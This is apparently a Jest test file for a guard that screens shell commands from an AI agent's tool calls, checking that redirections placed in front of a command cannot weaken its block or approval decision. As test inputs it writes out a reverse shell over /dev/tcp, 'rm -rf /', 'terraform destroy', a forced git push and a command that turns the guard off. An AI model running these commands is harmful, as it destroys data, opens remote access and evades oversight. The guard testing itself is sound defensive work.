/**
 * Redirections are read behind the command they belong to. How the second
 * reading behaves: it only adds, it runs at most once, and what people see and
 * approve is the call as written. The tables are in redirection-*.test.ts.
 */
import { afterEach, describe, expect, it } from '@jest/globals';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { approveRequest, consumeApproval, hashToolCall, recordPending } from '../action-approvals.js';
import * as guard from '../tool-action-guard.js';
import { SHAPES } from './fixtures/redirections.js';
import { failuresIn, isWeaker, judge, namesOf, RANK } from './fixtures/redirection-checks.js';

const { __furtherJudgingForTest, __shellReadingForTest, evaluateToolCall } = guard;
const seams: { __redirectionOrderForTest?: { judging?: (texts: string[]) => void; failed?: (error: unknown) => void } } = guard;
const __redirectionOrderForTest = seams.__redirectionOrderForTest ?? {};

const PUSH = 'git push --for' + 'ce';
const WIPE = 'r' + 'm -rf /';
const TEARDOWN = 'terra' + 'form des' + 'troy -auto-approve';
const LIMIT = 'script-check-time-limit';

/** Runs `f` and says how often the call was judged in the second order. */
function second<T>(f: () => T): { value: T; times: number } {
  let times = 0;
  __redirectionOrderForTest.judging = () => { times++; };
  try { return { value: f(), times }; } finally { delete __redirectionOrderForTest.judging; }
}

afterEach(() => {
  delete __redirectionOrderForTest.judging;
  delete __redirectionOrderForTest.failed;
  delete __shellReadingForTest.limit;
  delete __shellReadingForTest.read;
  delete __furtherJudgingForTest.evaluated;
});

describe('one rule for a redirection wherever it stands', () => {
  it.each([
    [`>log ${PUSH}`, PUSH], [`git >log push --for${'ce'}`, PUSH], [`env >log ${PUSH}`, `env ${PUSH}`],
    [`A=1 >log B=2 ${PUSH}`, `A=1 B=2 ${PUSH}`], [`echo a; >log ${PUSH}`, `echo a; ${PUSH}`],
    [`bash -c '>log ${PUSH}'`, `bash -c '${PUSH}'`], [`>git ${PUSH}`, PUSH],
  ])('%s', (shaped, plain) => {
    const v = judge(shaped);
    expect(v.decision).toBe(judge(plain).decision);
    expect(v.signals).toEqual(expect.arrayContaining(judge(plain).signals));
    expect(v.decision).not.toBe('allow');
  });

  it('keeps the signal of the target of the redirection', () => {
    expect(judge('> ~/.bashrc echo x').signals).toContain('modify-shell-startup');
    const v = judge(`> ~/.bashrc ${PUSH}`);
    expect(v.signals).toEqual(['modify-shell-startup']);
    expect(namesOf(v, judge(PUSH))).toEqual(expect.arrayContaining(['modify-shell-startup', ...judge(PUSH).signals]));
  });
});

describe('a network address on an interpreter', () => {
  const TARGETS = ['</dev/tcp/192.0.2.1/44', '<>/dev/tcp/192.0.2.1/44', '>/dev/tcp/192.0.2.1/44', '>&/dev/tcp/192.0.2.1/44', '</dev/udp/192.0.2.1/44'];
  it.each(['bash -i', 'sh', 'env bash -i', '/bin/bash'])('answers in front of %s as behind it', shell => {
    for (const target of TARGETS) {
      for (const end of ['', ' 0>&1', ' 2>&1']) {
        const behind = judge(`${shell} ${target}${end}`);
        const front = judge(`${target} ${shell}${end}`);
        expect({ target, end, weaker: isWeaker(behind, front) }).toEqual({ target, end, weaker: false });
      }
    }
    expect(judge(`${TARGETS[0]} ${shell} 0>&1`).signals).toContain('reverse-shell');
  });
});

describe('how the call is read', () => {
  const read = (command: string): string => {
    let texts = [command];
    __redirectionOrderForTest.judging = t => { texts = t; };
    judge(command);
    delete __redirectionOrderForTest.judging;
    return texts[0]!;
  };

  it.each([
    ['>log git x', 'git x ;>log'],
    ['git >log x', 'git x ;>log'],
    ['>a 2>&1 <b git x', 'git x ;>a 2>&1 <b'],
    ['A=1 >log B=2 git x', 'A=1 B=2 git x ;>log'],
    ['env >log git x', 'env git x ;>log'],
    ['>"a b" git x', 'git x ;>"a b"'],
    ['{fd}>log git x', 'git x ;{fd}>log'],
    ['echo a; >log git x && >b git y', 'echo a; git x ;>log && git y ;>b'],
    ['>log git x # a note', 'git x ;>log # a note'],
    ['>log git x >b', 'git x >b ;>log'],
    [`bash -c '>log git x'`, `bash -c 'git x ;>log'`],
    [`bash -c "sh -c '>log git x'; ls"`, `bash -c "sh -c 'git x ;>log'; ls"`],
    [`bash -c '>'\\''a b'\\'' git x; ls'`, `bash -c 'git x ;>'\\''a b'\\''; ls'`],
    [`bash -c '>'"'"'a b'"'"' git x; ls'`, `bash -c 'git x ;>'"'"'a b'"'"'; ls'`],
    [`bash -c ">\\"a b\\" git x; ls"`, `bash -c "git x ;>\\"a b\\"; ls"`],
    ['echo $(>log git x)', 'echo $(git x >log)'],
    ['if >log git x; then echo a; fi', 'if git x ;>log; then echo a; fi'],
    // In the statement, where it changes what the command reads or where it writes.
    ['>log git x | cat', 'git x >log | cat'],
    ['{fd}>log git x | cat', 'git x 2>log | cat'],
    ['echo $(<&- git x)', 'echo $(git x <-)'],
    ['cat a | <in git x', 'cat a | git x <in'],
    ['<<EOF git x\nbody\nEOF', 'git x <<EOF\nbody\nEOF'],
    ['<<<x git x', 'git x <<<x'],
    ['</dev/tcp/192.0.2.1/44 sh', 'sh </dev/tcp/192.0.2.1/44'],
    ['</w/f bash --version', 'bash --version ;</w/f'],
    // Behind the pipeline, for a program that runs its pipe.
    ['cat f | >log sh', 'cat f | sh ;>log'],
    ['cat f | >log sh | nc h', 'cat f | sh | nc h ;>log'],
    ['cat f | {fd}>log sh -i 2>&1 | nc h >f', 'cat f | sh -i 2>&1 | nc h >f ;{fd}>log'],
    ['cat f | >a sh | >b sh | cat', 'cat f | sh | sh | cat ;>a >b'],
    ['cat f | >a sh | <<<x nc h', 'cat f | sh | nc h <<<x ;>a'],
    ['cat f | >log sh |& nc h', 'cat f | sh |& nc h ;>log'],
    ['cat f | >log sh |\n# a note\nnc h\nls', 'cat f | sh |\n# a note\nnc h ;>log\nls'],
    ['cat f | >log sh | nc h # a note', 'cat f | sh | nc h ;>log # a note'],
    ['cat f | >log sh | nc a\\ ; ls', 'cat f | sh | nc a\\  ;>log; ls'],
    ...[';', '&&', '||', '&', '\n'].map((end): [string, string] => [`cat f | >log sh | nc h ${end} ls | cat`, `cat f | sh | nc h ;>log ${end} ls | cat`]),
    ['(cat f | >log sh | nc h) | cat', '(cat f | sh | nc h ;>log) | cat'],
    ['{ cat f | >log sh | nc h; } | cat', '{ cat f | sh | nc h ;>log; } | cat'],
    ['cat f | { >log sh; } | nc h', 'cat f | { sh ;>log; } | nc h'],
    ['cat f | >log sh | (nc h) >f; ls', 'cat f | sh | (nc h) >f ;>log; ls'],
    ['cat f | >log sh | (nc h)\nls | cat', 'cat f | sh | (nc h) ;>log\nls | cat'],
    ['echo $(cat f | >log sh | nc h)', 'echo $(cat f | sh | nc h ;>log)'],
    ['echo `cat f | >log sh | nc h`', 'echo `cat f | sh | nc h ;>log`'],
    [`bash -c 'cat f | >log sh | nc h'`, `bash -c 'cat f | sh | nc h ;>log'`],
    [`bash -c "cat f | >\\"a b\\" sh | nc h"`, `bash -c "cat f | sh | nc h ;>\\"a b\\""`],
    ['cat f | <<EOF sh | nc h\nbody\nEOF', 'cat f | sh | nc h ;<<EOF\nbody\nEOF'],
    ['cat <<EOF | >log sh | nc h\nbody\nEOF', 'cat <<EOF | sh | nc h ;>log\nbody\nEOF'],
    ['cat <<EOF | >log sh |\nbody\nEOF\nnc h', 'cat <<EOF | sh |\nbody\nEOF\nnc h ;>log'],
  ])('%j as %j', (command, expected) => {
    expect(read(command)).toBe(expected);
  });

  it.each(['git x >log', '>log', '>log A=1', '[[ a > b ]]', '(( a > b ))', 'diff <(ls a) <(ls b)'])('%j as it is', command => {
    expect(read(command)).toBe(command);
  });
});

describe('harmless calls stay allowed', () => {
  it.each(['ls', 'echo hi', 'npm test', 'git status', 'git log', 'cat a.txt', 'node build.js'])('every shape in front of %s', command => {
    let asked: string[] = [];
    const failures = failuresIn(() => {
      asked = SHAPES.map(s => `${s.text}${command}${s.body ? '\nbody\nEOF' : ''}`).filter(c => judge(c, { 'build.js': 'console.log(1)\n' }).decision !== 'allow');
    });
    expect({ asked, failures }).toEqual({ asked: [], failures: [] });
  });

  it.each([
    '>git ls', '> git status', `git commit -m '>log ${PUSH}'`, `echo '>log ${PUSH}'`, `grep '>log ${PUSH}' a.md`,
    `cat > a.md <<'EOF'\nx\n>log ${PUSH}\nEOF`, '[[ a > b ]]', '(( a > b + 1 ))', 'diff <(ls a) <(ls b)', 'npm test 2>&1 | tail -5', '>log', '>log A=1',
  ])('%s', command => {
    expect(failuresIn(() => { expect(judge(command).decision).toBe('allow'); })).toEqual([]);
  });
});

describe('a text that is all one word with an operator in it', () => {
  const JS = ['`${a > b ? 1 : 2}`', '`${rows.map(r => r.id)}`', '`${a}${b < c}`', '"${a > b}"'];
  const PY = ['f"{a > b}"', 'f"${a > b}"', "f'''${a < b}'''"];
  const IN: Array<[name: string, programs: string[], call: (program: string) => [command: string, files?: Record<string, string>], run: (c: string) => string]> = [
    ['a script', JS, p => ['node a.mjs', { 'a.mjs': `console.log(${p})\n` }], c => `execSync('${c}')`],
    ['node -e', JS, p => [`node -e '${`console.log(${p})`.replace(/'/g, `'\\''`)}'`], c => `execSync("${c}")`],
    ['a here-document for node', JS, p => [`node - <<'E'\nconsole.log(${p})\nE`], c => `execSync('${c}')`],
    ['a Python script', PY, p => ['python3 a.py', { 'a.py': `print(${p})\n` }], c => `os.system('${c}')`],
    ['a here-document for Python', PY, p => [`python3 - <<'E'\nprint(${p})\nE`], c => `os.system('${c}')`],
  ];

  it.each(IN)('is read once in %s', (_name, programs, call, run) => {
    for (const p of programs) {
      let v = judge('ls');
      expect(failuresIn(() => { v = judge(...call(p)); })).toEqual([]);
      expect({ p, decision: v.decision, late: v.signals.includes(LIMIT) }).toEqual({ p, decision: 'allow', late: false });
      const plain = judge(...call(`${p}, ${run(TEARDOWN)}`));
      expect(plain.decision).toBe('require_approval');
      expect(failuresIn(() => { v = judge(...call(`${p}, ${run(`>log ${TEARDOWN}`)}`)); })).toEqual([]);
      expect({ p, weaker: isWeaker(plain, v), late: v.signals.includes(LIMIT) }).toEqual({ p, weaker: false, late: false });
    }
  });

  it('is read as a text of its own in a here-document without quotes', () => {
    for (const command of [PUSH, 'shield' + 'cortex guard posture off']) {
      expect(isWeaker(judge(`bash <<E\n${command}\nE`), judge(`bash <<E\n>log ${command}\nE`))).toBe(false);
    }
  });
});

describe('texts deep in one another', () => {
  const single = (c: string): string => `'${c.replace(/'/g, `'\\''`)}'`;
  const double = (c: string): string => `"${c.replace(/["\\$\`]/g, '\\$&')}"`;
  const within = (n: number, c: string, wrap: (c: string, i: number) => string): string => Array.from({ length: n }, (_, i) => i).reduce(wrap, c);
  const WRAPS: Array<[name: string, wrap: (c: string, i: number) => string]> = [
    ['eval', c => `eval ${single(c)}`], ['bash -c', (c, i) => `bash -c ${i % 2 ? double(c) : single(c)}`],
    ['a here-document', (c, i) => `bash <<'E${i}'\n${c}\nE${i}`], ['a here-document without quotes', (c, i) => `bash <<E${i}\n${c}\nE${i}`],
  ];

  it.each(WRAPS)('%s in itself keeps the decision and every signal', (_name, wrap) => {
    for (const command of [PUSH, WIPE, 'shield' + 'cortex guard posture off']) {
      for (let n = 1; n <= 8; n++) {
        expect({ n, weaker: isWeaker(judge(within(n, command, wrap)), judge(within(n, `>log ${command}`, wrap))) }).toEqual({ n, weaker: false });
      }
    }
  });

  it.each([5, 7])('eval, %i times', n => {
    const eachText: string[] = [];
    __redirectionOrderForTest.judging = t => { eachText.push(...t); };
    judge(within(n, '>log git x', WRAPS[0]![1]));
    expect(eachText).toContain(within(n, 'git x ;>log', WRAPS[0]![1]));
  });

  it.each([
    ['bash -c, 200 times', `${'bash -c '.repeat(200)}'>log ls'`], ['here-documents, 200 deep', within(200, '>log ls', WRAPS[2]![1])],
    ['here-documents without quotes, 200 deep', within(200, '>log ls', WRAPS[3]![1])], ['eval, 9 deep', within(9, '>log ls', WRAPS[0]![1])],
    ['bash -c, 9 deep', within(9, '>log ls', WRAPS[1]![1])], ['100 KiB of eval', `${'eval '.repeat(20_000)}>a b`],
    ['100 KiB of open templates', `node -e '${'`${ '.repeat(25_600)}'`], ['100 KiB of open templates with an operator', `node -e '${'`${a > '.repeat(14_000)}'`],
  ])('%s: no failure', (_name, command) => {
    expect(failuresIn(() => { judge(command); })).toEqual([]);
  });
});

describe('the second reading only adds', () => {
  const CALLS: Array<[name: string, command: string]> = [['allowed', '>log ls'], ['asked about', `>log ls; ${PUSH}`], ['blocked', `>log ls; ${WIPE}`]];

  it.each(CALLS)('when it throws, a call that is %s keeps its answer and at least asks', (name, command) => {
    const plain = judge(command);
    expect(RANK[plain.decision]).toBe({ allowed: 0, 'asked about': 1, blocked: 2 }[name]);
    __redirectionOrderForTest.judging = () => { throw new Error('no second reading'); };
    const v = judge(command);
    expect(isWeaker(plain, v)).toBe(false);
    expect(v.signals).toContain(LIMIT);
    expect(v.decision).toBe(plain.decision === 'block' ? 'block' : 'require_approval');
  });

  it.each(CALLS)('when its steps are spent, a call that is %s keeps its answer and at least asks', (_name, command) => {
    const plain = judge(command);
    let steps = 0;
    let before = 0;
    __shellReadingForTest.read = n => { steps += n; };
    __redirectionOrderForTest.judging = () => { before = steps; };
    judge(command);
    expect(before).toBeGreaterThan(0);
    const all = steps;
    delete __redirectionOrderForTest.judging;
    delete __shellReadingForTest.read;
    // A block found at once ends the second reading before it takes a step.
    expect(all > before).toBe(plain.decision !== 'block');
    for (let limit = before - 1; limit < all; limit += Math.max(1, Math.floor((all - before) / 20))) {
      __shellReadingForTest.limit = limit;
      const v = judge(command);
      expect(isWeaker(plain, v)).toBe(false);
      expect(v.signals).toContain(LIMIT);
      expect(v.decision).toBe(plain.decision === 'block' ? 'block' : 'require_approval');
    }
  });

  it('takes no steps from the first reading', () => {
    let steps = 0;
    __shellReadingForTest.read = n => { steps += n; };
    judge(PUSH);
    // Enough for the plain call and no more: the call with the shape asks at least.
    __shellReadingForTest.limit = steps;
    expect(isWeaker(judge(PUSH), judge(`>log ls; ${PUSH}`))).toBe(false);
  });

  it('reads a script on stdin the same way', () => {
    const files = { '/w/f': `>log ${PUSH}\n` };
    expect(isWeaker(judge('bash </w/f', { '/w/f': `${PUSH}\n` }), judge('</w/f bash', files))).toBe(false);
    expect(judge('</w/f bash', files).signals).toContain('git-force-push');
  });

  it('keeps the block of a later script behind large ones', () => {
    const files: Record<string, string> = {};
    for (let i = 1; i <= 9; i++) files[`s${i}.sh`] = `${`echo "step ${i}" # a line\n`.repeat(100)}${i === 9 ? `${WIPE}\n` : ''}`;
    const plain = Object.keys(files).map(f => `bash ${f}`).join('; ');
    expect(judge(plain, files).decision).toBe('block');
    const v = judge(`>log ${plain}`, files);
    expect(isWeaker(judge(plain, files), v)).toBe(false);
  });

  it('the first answer stands beside the second', () => {
    // Of two answers of one strength, the names of the second go on the record.
    const both = judge(`> ~/.bashrc echo x; >log ${PUSH}`);
    expect(both.signals).toEqual(['modify-shell-startup']);
    expect(both.extraSignals).toContain('git-force-push');
    expect(both.matches?.map(m => m.signal)).toContain('git-force-push');
    expect(both.reason).toContain('[also: git-force-push]');
    // With the redirection behind it this is a search, and only the text as written has the signal.
    const written = '>log grep -rn "nc -e" docs/';
    expect({ ...second(() => judge(written)), value: judge(written).signals }).toEqual({ times: 1, value: ['reverse-shell'] });
  });
});

describe('when the time for further scripts is spent', () => {
  const now = __furtherJudgingForTest.now;
  afterEach(() => { __furtherJudgingForTest.now = now; });

  const names = Array.from({ length: 40 }, (_, i) => `s${i}.sh`);
  const files = Object.fromEntries(names.map((n, i) => [n, `# ${i}\n${'echo a line of a script\n'.repeat(400)}`]));
  const timed = (command: string): { v: guard.ToolGuardVerdict; evaluations: number } => {
    let started = false;
    let evaluations = 0;
    // All the time goes by in the first evaluation, and none after it.
    __furtherJudgingForTest.now = () => { if (started) return 60_000; started = true; return 0; };
    __furtherJudgingForTest.evaluated = () => { evaluations++; };
    return { v: judge(`${command}; ${names.map(n => `bash ${n}`).join('; ')}`, files), evaluations };
  };

  it.each([
    ['the guard turned off', 'shield' + 'cortex guard posture off'], ['a force push', PUSH], ['a delete of everything', WIPE],
  ])('a redirection in front of %s keeps the decision and every signal, for one evaluation more', (_name, command) => {
    const plain = timed(command);
    const shaped = timed(`>log ${command}`);
    expect(plain.v.signals).toContain(LIMIT);
    expect(shaped.v.signals).toContain(LIMIT);
    expect(isWeaker(plain.v, shaped.v)).toBe(false);
    expect([plain.evaluations, shaped.evaluations]).toEqual([1, 2]);
  });

  it('there is no second comment reading', () => {
    expect(timed(`>log ${PUSH} # a 'note`).evaluations).toBe(2);
  });
});

describe('the second reading runs once', () => {
  const nested = (n: number): string => Array.from({ length: n }, (_, i) => (i % 2 ? `bash -c '>a echo ${i}'` : `>a echo ${i}`)).join('; ');

  it.each([1, 2, 500])('for %i redirections in one text', n => {
    expect(second(() => judge(`${'>a '.repeat(n)}ls`)).times).toBe(1);
    expect(second(() => judge('>a ls; '.repeat(n))).times).toBe(1);
  });

  it.each([1, 2, 500])('for %i redirections over nested texts and a script', n => {
    expect(second(() => judge(`${nested(n)}; bash x.sh`, { 'x.sh': '>a ls\n'.repeat(n) })).times).toBe(1);
  });

  it('evaluates the call twice as often as without the shape, however many there are', () => {
    const evaluations = (command: string): number => {
      let n = 0;
      __furtherJudgingForTest.evaluated = () => { n++; };
      judge(command);
      return n;
    };
    const once = evaluations('ls -l');
    expect([1, 2, 500].map(n => evaluations(`${'>a '.repeat(n)}ls -l`))).toEqual([2 * once, 2 * once, 2 * once]);
    expect(evaluations('ls -l >a')).toBe(once);
  });

  it('asks the resolver for each script as often as without the shape', () => {
    const asked = (command: string): number => {
      let n = 0;
      evaluateToolCall('Bash', { command }, undefined, { resolveScriptSource: () => { n++; return 'ls\n'; } });
      return n;
    };
    expect(asked('>a bash x.sh')).toBe(asked('bash x.sh >a'));
  });

  it.each(['ls', `${PUSH} >log`, 'ls >a 2>&1 | tail', 'A=1 >log', '>log', `echo 'a > b'`, 'bash x.sh', 'cat <<EOF\n> quoted\nEOF'])('never without the shape: %s', command => {
    expect(second(() => judge(command, { 'x.sh': 'ls >a\n' })).times).toBe(0);
  });
});

describe('what people see is the call as written', () => {
  const shaped = { command: `>log ${PUSH}` };
  const plain = { command: `${PUSH} >log` };

  it.each([['in front', shaped, plain], ['behind', plain, shaped]])('an approval of the redirection %s opens it in that place only', (_name, own, other) => {
    const home = mkdtempSync(join(tmpdir(), 'sc-order-'));
    try {
      const v = evaluateToolCall('Bash', own);
      const { hash } = recordPending({ tool: 'Bash', input: own, summary: own.command, signals: v.signals }, { home });
      expect(hash).toBe(hashToolCall('Bash', own));
      expect(hash).not.toBe(hashToolCall('Bash', other));
      expect(approveRequest(hash, { home }).ok).toBe(true);
      expect(consumeApproval('Bash', other, { home })).toBeNull();
      expect(consumeApproval('Bash', own, { home })?.hash).toBe(hash);
    } finally { rmSync(home, { recursive: true, force: true }); }
  });

  it('leaves the arguments alone', () => {
    const args = Object.freeze({ command: `>log ${PUSH}` });
    evaluateToolCall('Bash', args);
    expect(args).toEqual({ command: `>log ${PUSH}` });
  });

  it.each([`>log ${PUSH}`, `git >log push --for${'ce'}`, `echo a; >"a b" ${PUSH}`])('shows an excerpt of %s', command => {
    const v = judge(command);
    expect(v.matches?.some(m => m.signal === 'git-force-push')).toBe(true);
    for (const m of v.matches!.filter(e => e.span !== 'found in this command')) {
      expect(command).toContain(m.span);
    }
  });

  it('names the file and line of the script as it is', () => {
    const files = { 'x.sh': `echo a\necho b\n>log ${PUSH} origin main\n` };
    const m = judge('bash x.sh', files).matches?.find(e => e.source === 'x.sh');
    expect({ line: m?.line, inFile: files['x.sh'].includes(m?.span ?? '-') }).toEqual({ line: 3, inFile: true });
  });

  it('asks for the review of a script with the text of the file', () => {
    const text = `>log ${PUSH}\n`;
    const seen = new Set<string>();
    evaluateToolCall('Bash', { command: 'bash x.sh' }, undefined, { resolveScriptSource: () => text, isReviewedScript: (_path: string, t: string) => { seen.add(t); return false; } });
    expect([...seen]).toEqual([text]);
  });
});

describe('time', () => {
  const N = 100 * 1024;
  const fill = (part: string): string => part.repeat(Math.ceil(N / part.length)).slice(0, N);
  /** The least of three, as other work on the machine only adds. */
  const cpu = (command: string): number => Math.min(...[1, 2, 3].map(() => {
    const start = process.cpuUsage();
    judge(command);
    const { user, system } = process.cpuUsage(start);
    return (user + system) / 1000;
  }));

  it.each([
    ['>a ', fill('>a ')], ['>a b;', fill('>a b;')], ['<<<x ', fill('<<<x ')], ['A=1 >a ', fill('A=1 >a ')], ['>a b c ', fill('>a b c ')],
    ['(>a b', fill('(>a b')], ['many, then one long word', fill('>a ').slice(0, N / 2) + 'x'.repeat(N / 2)],
  ])('100 KiB of %s', (_name, command) => {
    expect(cpu(command)).toBeLessThan(2_000);
  }, 60_000);
});
